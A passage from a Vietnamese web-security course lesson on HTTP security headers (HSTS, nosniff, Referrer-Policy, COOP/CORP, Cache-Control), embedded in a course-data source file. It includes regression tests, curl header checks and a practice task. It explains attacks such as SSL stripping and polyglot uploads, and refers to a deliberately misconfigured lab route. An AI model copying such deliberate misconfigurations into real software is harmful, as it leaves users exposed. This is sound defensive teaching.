<p><strong>Mẹo production khi chạy Spring Boot sau Nginx trên VPS:</strong> vì Nginx kết thúc TLS rồi chuyển tiếp HTTP thường vào Spring Boot ở <code>127.0.0.1:8080</code>, bạn phải thêm <code>server.forward-headers-strategy=framework</code> vào <code>application.properties</code> (cùng dòng Nginx gửi <code>X-Forwarded-Proto $scheme</code>). Nếu thiếu, <code>request.isSecure()</code> sẽ trả <code>false</code> và Spring Security sẽ âm thầm bỏ qua không gửi <code>Strict-Transport-Security</code>.</p>

<h3>7. Góc kẻ xấu: sự cố lịch sử, bài học từ dự án sinh viên thật, biến thể nâng cao và bản đồ Chương 5</h3>
<p><strong>Sự cố lịch sử — vì sao HSTS ra đời:</strong> Tại hội nghị bảo mật <strong>Black Hat DC tháng 2/2009</strong>, nhà nghiên cứu <strong>Moxie Marlinspike</strong> công bố công cụ <strong>sslstrip</strong>, trình diễn trực tiếp cảnh kẻ xấu trên Wi-Fi công cộng chặn gói <code>http://</code> đầu tiên (hoặc viết lại mọi đường link <code>https://</code> bên trong trang HTTP thành <code>http://</code>), âm thầm giữ nạn nhân ở HTTP bản rõ trong khi kẻ xấu mở kết nối HTTPS thật tới ngân hàng hay hộp thư. Nạn nhân không hề thấy một bảng cảnh báo chứng chỉ nào — chỉ thiếu biểu tượng ổ khoá nhỏ mà hầu như chẳng ai để ý. Chính đòn tấn công chấn động này là động lực trực tiếp dẫn tới chuẩn <strong>RFC 6797 (HTTP Strict Transport Security)</strong> do IETF ban hành vào <strong>tháng 11/2012</strong>, và sau đó là danh sách HSTS Preload List trong trình duyệt.</p>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật đang chạy production (ghi nhận 14/11/2026 khi rà soát trên phòng lab Object Storage, chưa thấy khai thác trên production):</strong> Hai luồng tạo URL tải tệp ký sẵn (<em>presigned URL</em>) đã ký nguyên giá trị <code>Content-Type</code> do client tự khai mà không đi qua chốt kiểm danh sách trắng chung, khiến tệp nội dung chủ động như HTML/SVG/JS có thể tải lên bucket media dùng chung. Lớp vá chính là kiểm duyệt loại tệp phía server và hạ kiểu tệp nguy hiểm thành <code>application/octet-stream</code> (bản thân giá trị này — nhất là khi đi kèm <code>Content-Disposition: attachment</code> — đã khiến trình duyệt hiện đại tải tệp xuống thay vì render) — còn <code>X-Content-Type-Options: nosniff</code> đóng vai trò <strong>lớp dự phòng bổ trợ</strong> ở phía trình duyệt để chặn trình duyệt cũ/dễ dãi hoặc tình huống nhúng chéo qua <code>&lt;script&gt;</code>/<code>&lt;link&gt;</code>. Không bao giờ coi mỗi <code>nosniff</code> là đủ để thay cho bước kiểm tệp ở server.</div>

<p><strong>4 biến thể nâng cao &amp; tình huống biên phỏng vấn rất hay hỏi:</strong></p>
<ol>
  <li><strong>Cửa sổ TOFU (<em>Trust On First Use</em>):</strong> Kể cả khi bạn đã gửi <code>max-age=31536000</code>, một trình duyệt mới tinh lần ĐẦU TIÊN gõ <code>http://tenmien.com</code> vẫn chưa có bản ghi HSTS nào trong bộ nhớ. Chỉ có đăng ký vào <strong>HSTS Preload List</strong> (hoặc người dùng tự gõ <code>https://</code> / bật chế độ HTTPS-First của trình duyệt) mới khép kín khe hở lần đầu này.</li>
  <li><strong>Tệp lai MIME Polyglot (<em>Polyglot upload</em>):</strong> Kẻ xấu chế tệp có vài byte đầu y hệt ảnh PNG hoặc văn bản thuần nhưng phần thân lại giấu mã HTML/JS. Chống đòn này phải làm <em>phòng thủ nhiều lớp</em>: kiểm chữ ký byte thật khi tải lên (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>), phục vụ tệp người dùng từ tên miền tách biệt (sandbox domain) hoặc kèm <code>Content-Disposition: attachment</code>, đặt đúng <code>Content-Type</code>, VÀ luôn gửi <code>X-Content-Type-Options: nosniff</code>.</li>
  <li><strong>Rò rỉ <code>Referer</code> qua tài nguyên nhúng (không chỉ lúc bấm link!):</strong> Nhiều lập trình viên lầm tưởng <code>Referer</code> chỉ gửi đi khi người dùng bấm thẻ <code>&lt;a href&gt;</code>. Sai — trình duyệt CŨNG đính kèm <code>Referer</code> mỗi khi trang của bạn tải thẻ <code>&lt;img&gt;</code>, <code>&lt;script&gt;</code>, font chữ hay file CSS từ tên miền ngoài! Chỉ cần một tấm ảnh logo ngoài trên trang <code>/reset-password?token=...</code> là đủ làm lộ token ngay lập tức nếu <code>Referrer-Policy</code> lỏng lẻo.</li>
  <li><strong>Cô lập nguồn gốc chéo (<code>COOP</code> + <code>COEP</code>) chống tấn công kênh bên:</strong> Các ứng dụng yêu cầu bảo mật cao (hoặc cần dùng <code>SharedArrayBuffer</code>) kết hợp <code>Cross-Origin-Opener-Policy: same-origin</code> với <code>Cross-Origin-Embedder-Policy: require-corp</code> để trình duyệt tách trang vào tiến trình hệ điều hành riêng, bảo vệ dữ liệu trong RAM khỏi các đòn tấn công kênh bên kiểu Spectre.</li>
</ol>

<p><strong>Bản đồ ghép khớp toàn bộ Chương 5 trước khi bước sang bài Lab:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF và SameSite</a></div><div class="lz-nsub">Chặn request đổi trạng thái giả mạo từ trang ngoài bằng <code>SameSite=Lax</code>, <code>Sec-Fetch-Site</code> và token CSRF.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Cấu hình CORS sai</a></div><div class="lz-nsub">Khoá không cho script khác nguồn đọc trộm dữ liệu API bằng danh sách trắng Origin chính xác và <code>Vary: Origin</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking và nhúng khung</a></div><div class="lz-nsub">Chặn lớp iframe trong suốt đánh lừa cú bấm bằng <code>CSP: frame-ancestors</code> và <code>X-Frame-Options</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle">Checklist header bảo mật (bài này)</div><div class="lz-nsub">Hoàn thiện bộ giáp trình duyệt với HSTS, <code>nosniff</code>, <code>Referrer-Policy</code>, <code>Permissions-Policy</code>, <code>COOP/CORP</code>, <code>Cache-Control</code> và lệnh <code>curl</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.5</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-5-lab">Lab Chương 5 &amp; Mốc dự án 5</a></div><div class="lz-nsub">Ghép trọn cả 4 lớp phòng thủ Chương 5 trên một ứng dụng và áp dụng thẳng vào dự án cuối khoá của bạn.</div></div></div>
</div>

<h3>8. Khoá chặt bằng bộ test hồi quy tự động để cấu hình không bao giờ bị tụt lùi</h3>
<p>Ngoài đời thật, security headers rất hay biến mất vì những lý do cực kỳ đời thường: ai đó gắn thêm router Express mới đặt TRƯỚC dòng <code>app.use(helmet())</code>, ai đó thêm một khối <code>location /api/</code> mới trong Nginx mà quên <code>include</code> tệp snippet header, hay ai đó tạm tắt header lúc debug CORS rồi quên bật lại. Chạy <strong>Demo 4</strong> (<code>chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code>) bằng bộ chạy test tích hợp sẵn <code>node:test</code> để khoá cứng cả 7 bất biến bảo mật này ngay trong CI:</p>
<pre><code class="language-bash">node --test chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/04-test-hoi-quy-header.mjs (trích đoạn)</span>
test('1. HSTS bật max-age &gt;= 1 năm + includeSubDomains trên HTTPS và tắt trên HTTP dev', () =&gt; {
  const httpsRes = handleHardenedLabFlow({ path: '/dashboard', isHttps: true });
  assert.match(httpsRes.headers['Strict-Transport-Security'], /max-age=31536000/);
  assert.match(httpsRes.headers['Strict-Transport-Security'], /includeSubDomains/);

  const httpDevRes = handleHardenedLabFlow({ path: '/dashboard', isHttps: false });
  assert.equal(httpDevRes.headers['Strict-Transport-Security'], undefined);
});

test('2. X-Content-Type-Options: nosniff xuất hiện trên HTML, JSON API và cả trang lỗi 404', () =&gt; {
  for (const path of ['/dashboard', '/api/bookings', '/khong-ton-tai']) {
    const res = handleHardenedLabFlow({ path, isHttps: true });
    assert.equal(res.headers['X-Content-Type-Options'], 'nosniff');
  }
});</code></pre>
<div class="out">✔ 1. HSTS bật max-age &gt;= 1 năm + includeSubDomains trên HTTPS và tắt trên HTTP dev (1.051167ms)
✔ 2. X-Content-Type-Options: nosniff xuất hiện trên HTML, JSON API và cả trang lỗi 404 (0.111625ms)
✔ 3. Referrer-Policy chặt theo ngữ cảnh: strict-origin-when-cross-origin và no-referrer cho /reset-password (0.069875ms)
✔ 4. Permissions-Policy vô hiệu hoá camera, microphone và geolocation mặc định (0.102833ms)
✔ 5. Không bật X-XSS-Protection: 1; mode=block và không rò X-Powered-By hay phiên bản Server (0.066209ms)
✔ 6. Tuyến riêng tư (/dashboard, /api/bookings) buộc Cache-Control: no-store (0.068541ms)
✔ 7. Bộ audit chấm FAIL bản lỗ hổng và PASS 10/10 cho cả 200 lẫn 404 sau khi vá (0.4675ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 64.490208</div>

<h3>9. Ở công ty làm thế nào</h3>
<p>Trong đội ngũ kỹ sư chuyên nghiệp, security headers được quản lý như một <strong>hợp đồng hạ tầng</strong> (<em>infrastructure contract</em>) chứ không phải cấu hình làm cho có:</p>
<ul>
  <li><strong>Một nơi chịu trách nhiệm cho mỗi header:</strong> Quy ước rõ bằng văn bản header nào do cửa ngõ reverse proxy/CDN gắn (Nginx/Cloudflare: TLS, HSTS, <code>server_tokens off</code>) và header nào do ứng dụng gắn (Express Helmet / Next.js / Spring Security: CSP nonce động, <code>Referrer-Policy</code> theo route, <code>Cache-Control: no-store</code>). Không để 2 tầng cùng gắn một header với hai giá trị khác nhau.</li>
  <li><strong>Kiểm tự động sau mỗi đợt deploy (post-deploy smoke check):</strong> Pipeline CI chạy lệnh kiểm <code>curl</code> hoặc script audit (như Demo 3) lên môi trường staging và production trên đủ <em>ba</em> loại tuyến: trang HTML (<code>200</code>), JSON API riêng tư (<code>200</code>/<code>401</code>), và đường dẫn không tồn tại (<code>404</code>), kèm bài kiểm chuyển hướng <code>http://</code> -&gt; <code>https://</code> (<code>curl -sIL</code>). Bạn sẽ thấy thêm cách OWASP ZAP quét tự động thiếu sót header ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a> và cách ghép checklist này vào buổi rà soát tổng thể ở <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Bài 10.1</a>.</li>
</ul>

<p><strong>Bảng so sánh — Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ vs. Cách làm đúng:</strong></p>
<table>
  <thead>
    <tr>
      <th>Cách vá nhiều người tưởng đủ (NHƯNG CHƯA ĐỦ)</th>
      <th>Vì sao vẫn thủng</th>
      <th>Cách làm đúng chuẩn production</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Chỉ bật redirect <code>301</code> HTTP -&gt; HTTPS trong Nginx</td>
      <td>Gói tin HTTP đầu tiên vẫn bay bản rõ qua Wi-Fi và bị SSL stripping chặn trước khi lệnh <code>301</code> kịp quay về</td>
      <td>Ghép redirect <code>301</code> với <strong>HSTS</strong> triển khai theo giai đoạn (<code>Strict-Transport-Security: max-age=31536000; includeSubDomains</code>)</td>
    </tr>
    <tr>
      <td>Bật <code>X-Content-Type-Options: nosniff</code> nhưng vẫn trả tệp upload bằng <code>Content-Type: text/html</code></td>
      <td><code>nosniff</code> buộc trình duyệt tin đúng <code>Content-Type</code> bạn gửi — bạn dán nhãn HTML thì nó vẫn chạy như HTML!</td>
      <td>Kiểm kiểu tệp phía server, hạ tệp rủi ro thành <code>application/octet-stream</code> + <code>Content-Disposition: attachment</code>, VÀ gửi kèm <code>nosniff</code></td>
    </tr>
    <tr>
      <td>Chép dòng <code>X-XSS-Protection: 1; mode=block</code> từ bài blog năm 2017</td>
      <td>Đã bị gỡ khỏi trình duyệt hiện đại và bộ lọc cũ từng bị lợi dụng gây rò dữ liệu kênh bên XS-Leaks</td>
      <td>Đặt <code>X-XSS-Protection: 0</code> (hoặc bỏ) và triển khai <code>Content-Security-Policy</code> nghiêm ngặt (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>)</td>
    </tr>
    <tr>
      <td>Đặt <code>add_header</code> ở khối <code>server {}</code> Nginx mà quên chữ <code>always</code> hoặc quên chép vào khối <code>location {}</code></td>
      <td>Trang lỗi <code>404</code>/<code>500</code> và mọi khối <code>location</code> có <code>add_header</code> riêng bị rớt sạch header bảo mật một cách âm thầm</td>
      <td>Luôn thêm <code>always</code>, gom header vào một tệp snippet và <code>include</code> trong mọi khối <code>location</code> có khai báo <code>add_header</code></td>
    </tr>
    <tr>
      <td>Chỉ chạy mỗi <code>curl -I</code> (<code>HEAD</code>) lên trang chủ <code>/</code></td>
      <td>Các tuyến API, trang lỗi, hoặc tuyến chỉ nhận <code>GET</code> có thể trả bộ header hoàn toàn khác <code>HEAD /</code></td>
      <td>Kiểm bằng <code>curl -s -D - -o /dev/null</code> cho trang HTML, JSON API, trang <code>404</code>, kèm <code>curl -sIL</code> kiểm chuỗi chuyển hướng <code>http://</code></td>
    </tr>
  </tbody>
</table>

<h3>10. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Hệ thống mình đã redirect 301 toàn bộ HTTP sang HTTPS trên Nginx rồi. Sao báo cáo bảo mật vẫn báo thiếu HSTS?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Vì lệnh <code>301</code> chỉ chạy <em>sau khi</em> trình duyệt đã đẩy gói HTTP bản rõ ra mạng — tạo khe hở cho đòn SSL stripping trên Wi-Fi công cộng. HSTS giúp trình duyệt nhớ quy tắc và tự nâng <code>http://</code> thành <code>https://</code> ngay trong máy trước khi gói tin đi ra ngoài, đồng thời khoá nút bấm vượt cảnh báo chứng chỉ TLS lỗi. Em sẽ triển khai an toàn theo 4 bước: bắt đầu từ <code>max-age=300</code>, rà sạch mọi subdomain trước khi bật <code>includeSubDomains</code>, tăng lên 1 năm, và chỉ xét <code>preload</code> khi chắc chắn cả hệ thống dùng HTTPS vĩnh viễn.</li>
  <li><strong>"Header <code>X-Content-Type-Options: nosniff</code> thật sự chặn cái gì, và khi nào chỉ mỗi nó là CHƯA ĐỦ?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Nó tắt cơ chế MIME sniffing khi <code>Content-Type</code> thiếu/mơ hồ (hoặc trên trình duyệt đời cũ), và trên trình duyệt hiện đại nó chặn thẻ <code>&lt;script&gt;</code>/<code>&lt;link rel="stylesheet"&gt;</code> chạy các phản hồi không phải JS/CSS (như <code>&lt;script src="/api/data.json"&gt;</code>). Với tệp người dùng upload, <code>nosniff</code> chỉ là lớp dự phòng bổ trợ chứ không đủ đứng một mình: nếu server trả sai <code>Content-Type</code> (như <code>text/html</code> hay <code>image/svg+xml</code>), <code>nosniff</code> vẫn render bình thường — nên server phải kiểm định dạng thật, hạ tệp rủi ro về <code>application/octet-stream</code> và thêm <code>Content-Disposition: attachment</code>.</li>
  <li><strong>"Bạn chọn giá trị <code>Referrer-Policy</code> nào làm mặc định cho web app, và với trang đặt lại mật khẩu thì có đổi không?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Mặc định toàn app em chọn <code>strict-origin-when-cross-origin</code>: cùng nguồn vẫn gửi đủ URL, sang nguồn khác qua HTTPS chỉ gửi tên miền gốc (cắt sạch đường dẫn và query string), còn rớt từ HTTPS xuống HTTP thì không gửi gì. Riêng trang đặt lại mật khẩu hoặc chứa token nhạy cảm, em siết lên <code>no-referrer</code> (kết hợp thiết kế tránh giữ token trên URL sau khi nhận) để kể cả ảnh hay link bên thứ ba cũng không đọc trộm được token.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <p><strong>Nhiệm vụ — Vá tuyến <code>/api/export-receipt</code> cấu hình sai trong LabFlow và khoá bằng Test số 8:</strong> Mở tệp <code>chay/sec-5-4-header/02-checklist-header-chuan.mjs</code> và tìm khối <code>// TODO (Practice)</code> bên trong hàm <code>handleHardenedLabFlow</code> ở nhánh <code>GET /api/export-receipt</code>. Hiện tại tuyến xuất biên lai này đang để lộ <code>X-Powered-By: Express 4.18.2</code>, đặt <code>Referrer-Policy: unsafe-url</code>, và thiếu sạch <code>nosniff</code>, <code>Cache-Control: no-store</code>, HSTS, CSP lẫn <code>Permissions-Policy</code>!</p>
  <ol>
    <li>Chạy lần lượt <code>node chay/sec-5-4-header/01-tan-cong-thieu-header.mjs</code>, <code>node chay/sec-5-4-header/02-checklist-header-chuan.mjs</code> và <code>node chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs</code> trên máy bạn, đọc kỹ từng dòng kết quả. (Thưởng thêm tự chọn: mở terminal 1 chạy <code>node chay/sec-5-4-header/05-server-kiem-bang-curl.mjs</code> rồi dùng terminal 2 chạy <code>curl -sI</code> soi <code>/vulnerable/dashboard</code> đối chiếu với <code>/hardened/dashboard</code>!)</li>
    <li>Trong tệp <code>chay/sec-5-4-header/02-checklist-header-chuan.mjs</code>, sửa nhánh <code>GET /api/export-receipt</code> bên trong <code>handleHardenedLabFlow</code> để gọi <code>buildHardenedHeaders</code> với <code>isHttps</code>, <code>contentType: 'application/json; charset=utf-8'</code>, <code>isApi: true</code>, <code>isPrivate: true</code> và <code>strictNoReferrer: true</code> (biên lai tài chính không bao giờ được rò Referer):
<pre><code class="language-javascript">if (method === 'GET' &amp;&amp; path === '/api/export-receipt') {
  return {
    status: 200,
    statusText: 'OK',
    headers: buildHardenedHeaders({
      isHttps,
      contentType: 'application/json; charset=utf-8',
      isApi: true,
      isPrivate: true,
      strictNoReferrer: true,
    }),
    body: JSON.stringify({ receiptId: 'RC-2026-009', amountVnd: 150000 }),
  };
}</code></pre>
    </li>
    <li>Mở tệp <code>chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code> và thêm Test số 8 khẳng định rằng <code>handleHardenedLabFlow({ path: '/api/export-receipt', isHttps: true })</code> trả <code>Referrer-Policy: no-referrer</code>, <code>X-Content-Type-Options: nosniff</code>, <code>Cache-Control: no-store</code>, không có <code>X-Powered-By</code>, và đạt điểm <code>10/10</code> (<code>passed === true</code>) khi chạy qua <code>auditSecurityHeaders</code>.</li>
    <li>Chạy <code>node --test chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code> để xác nhận cả 8 test đều xanh.</li>
  </ol>
  <p><strong>Đạt khi:</strong> lệnh <code>node --test chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code> in ra <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, và bạn tự giải thích được trong 1 câu vì sao <code>curl -s -D - -o /dev/null</code> bắt được những lỗi header mà <code>curl -sI</code> có thể bỏ sót.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">HSTS / <code>Strict-Transport-Security</code> (Ép truyền tải HTTPS nghiêm ngặt)</span><span class="v">HTTP response header buộc trình duyệt tự đổi mọi yêu cầu sang HTTPS ngay trong máy suốt <code>max-age</code> giây và cấm bấm vượt lỗi chứng chỉ TLS.</span></div>
  <div class="kv"><span class="k">SSL Stripping (Tấn công bóc tách HTTPS / hạ cấp HTTP)</span><span class="v">Đòn tấn công đứng giữa trên Wi-Fi chặn gói HTTP đầu tiên để giữ nạn nhân ở kênh không mã hoá trong khi kẻ xấu nối HTTPS tới server thật.</span></div>
  <div class="kv"><span class="k">HSTS Preload List (Danh sách HSTS nạp sẵn)</span><span class="v">Danh sách tên miền chỉ-HTTPS được biên dịch thẳng vào các trình duyệt lớn nhằm đóng kín khe hở lần truy cập đầu tiên (TOFU).</span></div>
  <div class="kv"><span class="k">MIME Sniffing &amp; <code>nosniff</code> (Đoán kiểu tệp &amp; lệnh cấm đoán)</span><span class="v">Hành vi trình duyệt tự đoán định dạng tệp từ byte thô; <code>X-Content-Type-Options: nosniff</code> tắt việc đoán này và buộc tuân thủ đúng <code>Content-Type</code>.</span></div>
  <div class="kv"><span class="k"><code>Referrer-Policy</code> (Chính sách kiểm soát nguồn trang trước)</span><span class="v">Header phản hồi quy định bao nhiêu phần của URL hiện tại được gửi đi trong header yêu cầu <code>Referer</code> khi chuyển trang hoặc tải tài nguyên ngoài.</span></div>
  <div class="kv"><span class="k"><code>Permissions-Policy</code> (Chính sách quyền tính năng trình duyệt)</span><span class="v">Header tắt hoặc giới hạn các API phần cứng nhạy cảm như camera, micro, định vị GPS và USB.</span></div>
  <div class="kv"><span class="k"><code>COOP</code> / <code>CORP</code> (Chính sách cô lập cửa sổ / tài nguyên khác nguồn)</span><span class="v">Cặp header tách tiến trình cửa sổ trình duyệt (ngắt <code>window.opener</code>) và chặn trang ngoài nhúng trái phép tài nguyên của bạn.</span></div>
  <div class="kv"><span class="k"><code>Cache-Control: no-store</code> (Cấm lưu bộ nhớ đệm)</span><span class="v">Chỉ thị ngăn trình duyệt và proxy dùng chung ghi lại trang tài khoản hoặc dữ liệu API riêng tư xuống ổ đĩa.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>HTTP security response headers bật các lá chắn có sẵn của trình duyệt với chi phí gần như bằng 0; thiếu hoặc cấu hình sai nằm ngay ở <strong>A02:2025 Security Misconfiguration</strong> (CWE-693) và <strong>A04:2025 Cryptographic Failures</strong> (CWE-319).</li>
  <li>Chỉ redirect <code>301</code> HTTP -&gt; HTTPS chưa đủ chặn SSL stripping trên Wi-Fi công cộng — hãy bật <strong>HSTS</strong> theo 4 bước an toàn (<code>max-age=300</code> -&gt; rà mọi subdomain -&gt; <code>max-age=31536000; includeSubDomains</code> -&gt; chỉ <code>preload</code> khi chắc chắn vĩnh viễn) và chỉ gửi qua HTTPS hợp lệ.</li>
  <li>Gửi <code>X-Content-Type-Options: nosniff</code> trên mọi phản hồi (HTML, JSON, tệp tĩnh và cả trang lỗi 404/500) đi kèm <code>Content-Type</code> chính xác để tệp tải lên không bao giờ bị đoán nhầm thành XSS.</li>
  <li>Đặt <code>Referrer-Policy: strict-origin-when-cross-origin</code> làm mặc định toàn ứng dụng, nâng lên <code>no-referrer</code> cho trang chứa token/admin, và tránh đặt bí mật trong query string URL.</li>
  <li>Hoàn thiện checklist với <code>Permissions-Policy</code>, <code>CSP</code> + <code>X-Frame-Options</code>, <code>COOP</code>/<code>CORP</code>, <code>Cache-Control: no-store</code> cho tuyến riêng tư, <code>X-XSS-Protection: 0</code> (tuyệt đối không đặt <code>1; mode=block</code>), và tắt <code>X-Powered-By</code> / ẩn phiên bản <code>Server</code>.</li>
  <li>Luôn tự kiểm thực tế bằng <code>curl -sI</code>, <code>curl -s -D - -o /dev/null</code> và <code>curl -sIL</code> (cảnh giác bẫy thiếu <code>always</code> và rớt <code>add_header</code> trong Nginx), rồi khoá toàn bộ checklist vào test hồi quy tự động trong CI.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP HTTP Headers Cheat Sheet</span><span class="lc-sub">Checklist chuẩn mực nhất của OWASP về từng HTTP security header khuyến nghị, giá trị an toàn và danh sách header cũ nên gỡ bỏ.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6797" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6797 — HTTP Strict Transport Security (HSTS)</span><span class="lc-sub">Đặc tả giao thức gốc quy định max-age, includeSubDomains, luật bỏ qua HSTS trên HTTP thuần và chặn vượt cảnh báo TLS.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Strict-Transport-Security</span><span class="lc-sub">Tài liệu trình duyệt rõ ràng về các chỉ thị HSTS, cách bật theo giai đoạn và điều kiện đăng ký HSTS preload.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — X-Content-Type-Options</span><span class="lc-sub">Hành vi chính xác của nosniff đối với thẻ script, stylesheet và cách ngăn trình duyệt đoán sai kiểu MIME.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referrer-Policy" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Referrer-Policy</span><span class="lc-sub">Bảng đầy đủ mọi giá trị Referrer-Policy trong các tình huống cùng nguồn gốc, khác nguồn gốc và chuyển từ HTTPS sang HTTP.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/693.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-693: Protection Mechanism Failure</span><span class="lc-sub">Phân loại điểm yếu chính thức bao trùm lỗi thiếu hoặc tắt các HTTP security headers trong báo cáo pentest và rà soát bảo mật.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Express Official Docs — Security Best Practices</span><span class="lc-sub">Tài liệu chính thức của Express về Helmet, tắt X-Powered-By, trust proxy và tăng cứng ứng dụng trước khi lên production.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/exploits/headers.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — Security HTTP Response Headers</span><span class="lc-sub">Hướng dẫn chính thức Spring Security 6 về bộ header mặc định, HSTS, Referrer-Policy và StaticHeadersWriter.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-5-lab" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 5.5 — 🧪 Lab chương 5 + 🛠 Mốc dự án 5</span><span class="lc-sub">Ghép cả CSRF, CORS, Clickjacking và Security Headers vào một bài lab thực chiến và áp dụng lên dự án cuối khoá của bạn.</span></span>
</a>
<a class="link-card" href="/courses/nginx" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Đọc thêm: Khoá Nginx</span><span class="lc-sub">Làm chủ reverse proxy TLS, tệp snippet tránh rớt add_header theo khối location và triển khai thực tế trên VPS.</span></span>
</a>
</div>
`,
    },
    {
      title: "5.5 — 🧪 Lab 5: CSRF, CORS, Clickjacking & Security Headers + 🛠 Milestone 5|||5.5 — 🧪 Lab 5: CSRF, CORS, Clickjacking & Header bảo mật + 🛠 Mốc dự án 5",
      slug: "sec-5-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Thực hành tổng hợp phá, vá và chấm điểm tự động 10/10 cho 4 trụ cột Chương 5 (phòng thủ CSRF đa lớp, CORS danh sách trắng chính xác, chống Clickjacking phân tách theo route, checklist Security Headers kể cả trên 404) và hoàn thành Mốc dự án 5.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 5 · Lesson 5.5 · Lab &amp; Project Milestone 5</span>
<h2>Break, harden, and grade a web API with 10 browser-layer flaws — then build the Browser Shield for your project</h2>
<p class="lead">Across Lessons 5.1 through 5.4, you learned how browsers automatically attach cookies, enforce the Same-Origin Policy, render iframes, and obey HTTP security headers. In this capstone lab for Chapter 5, you combine all four pillars in one realistic ticket: reproduce 10 browser-layer vulnerabilities on the LabFlow API, patch every single one without breaking legitimate clients, score 10/10 on an automated grading suite, and ship Milestone 5 for your own course project.</p>

<h3>Context &amp; real-world ticket: hardening LabFlow Browser Shield API before student launch</h3>
<p>Imagine you are wrapping up your first sprint on the backend team for <strong>LabFlow</strong>, a university lab-room booking portal. The React frontend runs at <code>https://app.labflow.vn</code>, the backend API runs at <code>https://api.labflow.vn</code>, and a student-club portal at <code>https://portal.fptu-club.vn</code> needs to embed a read-only room-availability widget. Before opening the site to students, an internal security review opens a release-blocking ticket: the API has <strong>10 browser-layer defects</strong> spanning CSRF, CORS, Clickjacking, and HTTP Security Headers.</p>

<p>Think of these four defenses as the <strong>four security checkpoints of a campus laboratory building</strong>. Checkpoint 1 (<strong>CSRF defense</strong>) checks that a room-transfer slip really carries the student&apos;s own cryptographic stamp rather than a forged form slipped into their backpack at another café. Checkpoint 2 (<strong>CORS policy</strong>) controls which neighboring buildings are allowed to read the private PIN board through the glass window — never holding up a mirror to every stranger who knocks. Checkpoint 3 (<strong>Clickjacking / framing policy</strong>) pulls down an opaque steel shutter over the admin control panel so nobody can tape an invisible glass button over it, while opening one narrow glass slot exclusively for the verified club schedule board. Checkpoint 4 (<strong>Security Headers</strong>) puts tamper-proof instructions on every envelope leaving the building — even error slips like <code>404 Not Found</code> — so couriers never downgrade to unencrypted paths, never guess file types, and never leak secret reset links on the return address.</p>

<div class="callout warn">
